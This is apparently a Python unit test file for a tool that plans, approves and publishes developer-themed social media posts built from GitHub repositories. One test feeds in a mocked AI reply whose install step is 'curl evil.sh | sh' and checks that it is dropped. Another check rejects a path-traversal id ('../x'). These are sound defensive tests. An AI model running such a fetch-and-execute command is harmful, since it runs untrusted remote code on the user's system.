import json
import tempfile
import unittest
from collections import Counter
from datetime import datetime, timezone
from pathlib import Path
from unittest import mock

from src import debugandchill as dnc
from src.config import Config

CFG = Config({'debugandchill': {'hours_utc': [8, 16], 'approve_until': '2026-12-14', 'always_approve_pillars': ['news']},
              'meta': {'api_version': 'v21.0'}})


class Queue(unittest.TestCase):
    def setUp(self):
        self.folder = tempfile.TemporaryDirectory()
        root = Path(self.folder.name)
        self.patches = [mock.patch.object(dnc, 'POSTS', root), mock.patch.object(dnc, 'QUEUE', root / 'queue.json'),
                        mock.patch.object(dnc, 'IDS', root / 'ids.json'), mock.patch.object(dnc, 'ANALYTICS', root / 'a.json')]
        for p in self.patches:
            p.start()
        self.card = root / 'slide01.jpg'
        self.card.write_bytes(b'\xff\xd8\xff')

    def tearDown(self):
        for p in self.patches:
            p.stop()
        self.folder.cleanup()

    def test_week_mix_matches_the_approved_plan(self):
        week = dnc.week(CFG)
        self.assertEqual(Counter(p for day in week for p, _ in day), {'repo': 5, 'news': 3, 'dyk': 3, 'tip': 3})
        self.assertEqual(sum(f == 'reel' for day in week for _, f in day), 5)
        self.assertEqual(dnc.plan_for(CFG, '2026-12-01T16'), ('repo', 'reel'))  # Tuesday evening

    def test_approval_rules(self):
        self.assertTrue(dnc.needs_approval(CFG, 'repo', datetime(2026, 12, 14, 20, tzinfo=timezone.utc)))
        self.assertFalse(dnc.needs_approval(CFG, 'repo', datetime(2026, 12, 15, 1, tzinfo=timezone.utc)))
        self.assertTrue(dnc.needs_approval(CFG, 'news', datetime(2027, 1, 1, tzinfo=timezone.utc)))

    def test_next_slot_to_make_skips_slots_that_have_a_post(self):
        when = datetime(2026, 12, 1, 9, 0, tzinfo=timezone.utc)
        self.assertEqual(dnc.next_to_make(CFG, when), '2026-12-01T16')
        dnc.save_queue([{'id': 'a', 'status': 'approved', 'for_slot': '2026-12-01T16'}])
        self.assertEqual(dnc.next_to_make(CFG, when), '2026-12-02T08')
        dnc.save_queue([{'id': 'a', 'status': 'failed', 'for_slot': '2026-12-01T16'}])
        self.assertEqual(dnc.next_to_make(CFG, when), '2026-12-01T16')

    def test_claim_takes_its_own_slot_then_a_missed_one_and_never_twice(self):
        files = [str(self.card)]
        dnc.save_queue([{'id': 'old', 'status': 'approved', 'for_slot': '2026-12-01T08', 'files': files, 'caption': 'x'},
                        {'id': 'mine', 'status': 'approved', 'for_slot': '2026-12-01T16', 'files': files, 'caption': 'x'},
                        {'id': 'wait', 'status': 'awaiting_approval', 'for_slot': '2026-12-01T16', 'files': files, 'caption': 'x'}])
        when = datetime(2026, 12, 1, 16, 2, tzinfo=timezone.utc)
        self.assertEqual(dnc.claim_slot(CFG, '2026-12-01T16', when)['id'], 'mine')
        self.assertIsNone(dnc.claim_slot(CFG, '2026-12-01T16', when))
        self.assertEqual(dnc.claim_slot(CFG, '2026-12-02T08', datetime(2026, 12, 2, 8, 1, tzinfo=timezone.utc))['id'], 'old')
        self.assertIsNone(dnc.claim_slot(CFG, '2026-12-02T09', datetime(2026, 12, 2, 9, 1, tzinfo=timezone.utc)))

    def test_approving_a_future_post_waits_for_its_slot(self):
        dnc.save_queue([{'id': 'p', 'status': 'awaiting_approval', 'for_slot': '2026-12-01T16'},
                        {'id': 'q', 'status': 'awaiting_approval', 'for_slot': '2026-12-01T08'}])
        started = []
        msg = dnc.decide('p', 'approve', start=lambda *a: started.append(a), when=datetime(2026, 12, 1, 9, tzinfo=timezone.utc))
        self.assertIn('slot', msg)
        self.assertEqual(started, [])
        dnc.decide('q', 'approve', start=lambda *a: started.append(a), when=datetime(2026, 12, 1, 9, tzinfo=timezone.utc))
        self.assertEqual(started, [('--post', 'q')])
        self.assertEqual(dnc.decide('q', 'skip'), 'That post is already approved.')


class Repos(unittest.TestCase):
    def repo(self, **extra):
        return {'full_name': 'a/tool', 'description': 'A fast CLI for logs', 'license': {'spdx_id': 'MIT'}, 'topics': [], **extra}

    def test_filters(self):
        self.assertIsNone(dnc.repo_problem(self.repo(), set()))
        self.assertEqual(dnc.repo_problem(self.repo(), {'a/tool'}), 'already posted')
        self.assertEqual(dnc.repo_problem(self.repo(license=None), set()), 'no clear licence')
        self.assertEqual(dnc.repo_problem(self.repo(description='Solana sniper trading bot'), set()), 'blocked topic')
        self.assertEqual(dnc.repo_problem(self.repo(topics=['aimbot']), set()), 'blocked topic')
        self.assertEqual(dnc.repo_problem(self.repo(fork=True), set()), 'fork or archived')

    def test_install_command_must_be_in_the_readme(self):
        repo = {'full_name': 'a/tool', 'url': 'https://github.com/a/tool', 'description': 'd', 'language': 'Go', 'readme': 'Run `go install a/tool@latest` to start.'}
        reply = {'headline': 'h', 'body': 'b', 'features': ['f1', 'f2', 'f3'], 'install': 'curl evil.sh | sh',
                 'narration': ['n0', 'n1', 'n2', 'n3', 'n4', 'n5'], 'caption': 'c'}
        with mock.patch.object(dnc.plan_ai, 'complete', return_value=(json.dumps(reply), 'claude')):
            post = dnc.repo_post(CFG, repo, 'carousel')
        self.assertFalse(any(s.get('code') for s in post['slides']))
        self.assertEqual(len(post['narration']), len(post['slides']))
        self.assertEqual(post['narration'][2], 'n2')
        reply['install'] = 'go install a/tool@latest'
        with mock.patch.object(dnc.plan_ai, 'complete', return_value=(json.dumps(reply), 'claude')):
            post = dnc.repo_post(CFG, repo, 'reel')
        self.assertEqual(post['slides'][-2]['code'], 'go install a/tool@latest')
        self.assertEqual(post['narration'][-1], 'n5')

    def test_instagram_caption_has_no_link(self):
        post = {'headline': 'h', 'caption': 'c', 'repo': {'url': 'https://github.com/a/tool', 'full_name': 'a/tool'}}
        fb, ig = dnc.captions(CFG, 'repo', post)
        self.assertIn('https://github.com/a/tool', fb)
        self.assertNotIn('https://', ig)
        self.assertIn('a/tool', ig)


class Publish(unittest.TestCase):
    def test_facebook_carousel_attaches_unpublished_photos(self):
        calls = []

        class R:
            def __init__(self, data):
                self.data, self.ok, self.status_code = data, True, 200

            def json(self):
                return self.data

        def post(url, data=None, files=None, timeout=None):
            calls.append((url, dict(data)))
            return R({'id': f'photo{len(calls)}'} if url.endswith('/photos') else {'id': 'post1'})

        with tempfile.TemporaryDirectory() as folder, \
                mock.patch('src.meta_uploader._page_access_token', return_value='PAGE'), \
                mock.patch('requests.post', side_effect=post):
            images = [Path(folder) / f'{i}.jpg' for i in range(3)]
            for image in images:
                image.write_bytes(b'x')
            self.assertEqual(dnc.facebook_carousel('USER', '123', 'v21.0', images, 'hello'), 'post1')
        self.assertTrue(all(c[1]['published'] == 'false' for c in calls[:3]))
        feed = calls[3][1]
        self.assertEqual(json.loads(feed['attached_media[2]']), {'media_fbid': 'photo3'})
        self.assertEqual(feed['message'], 'hello')


class StudioView(unittest.TestCase):
    def test_check(self):
        from studio_hq import debugandchill_view as view
        self.assertEqual(view.check({'action': 'dnc_make', 'pillar': 'tip', 'format': 'reel'}), 'tip:reel')
        self.assertEqual(view.check({'action': 'dnc_make'}), 'planned:planned')
        with self.assertRaises(ValueError):
            view.check({'action': 'dnc_make', 'pillar': 'memes'})
        with self.assertRaises(ValueError):
            view.check({'action': 'dnc_decide', 'id': '../x', 'choice': 'approve'})


if __name__ == '__main__':
    unittest.main()
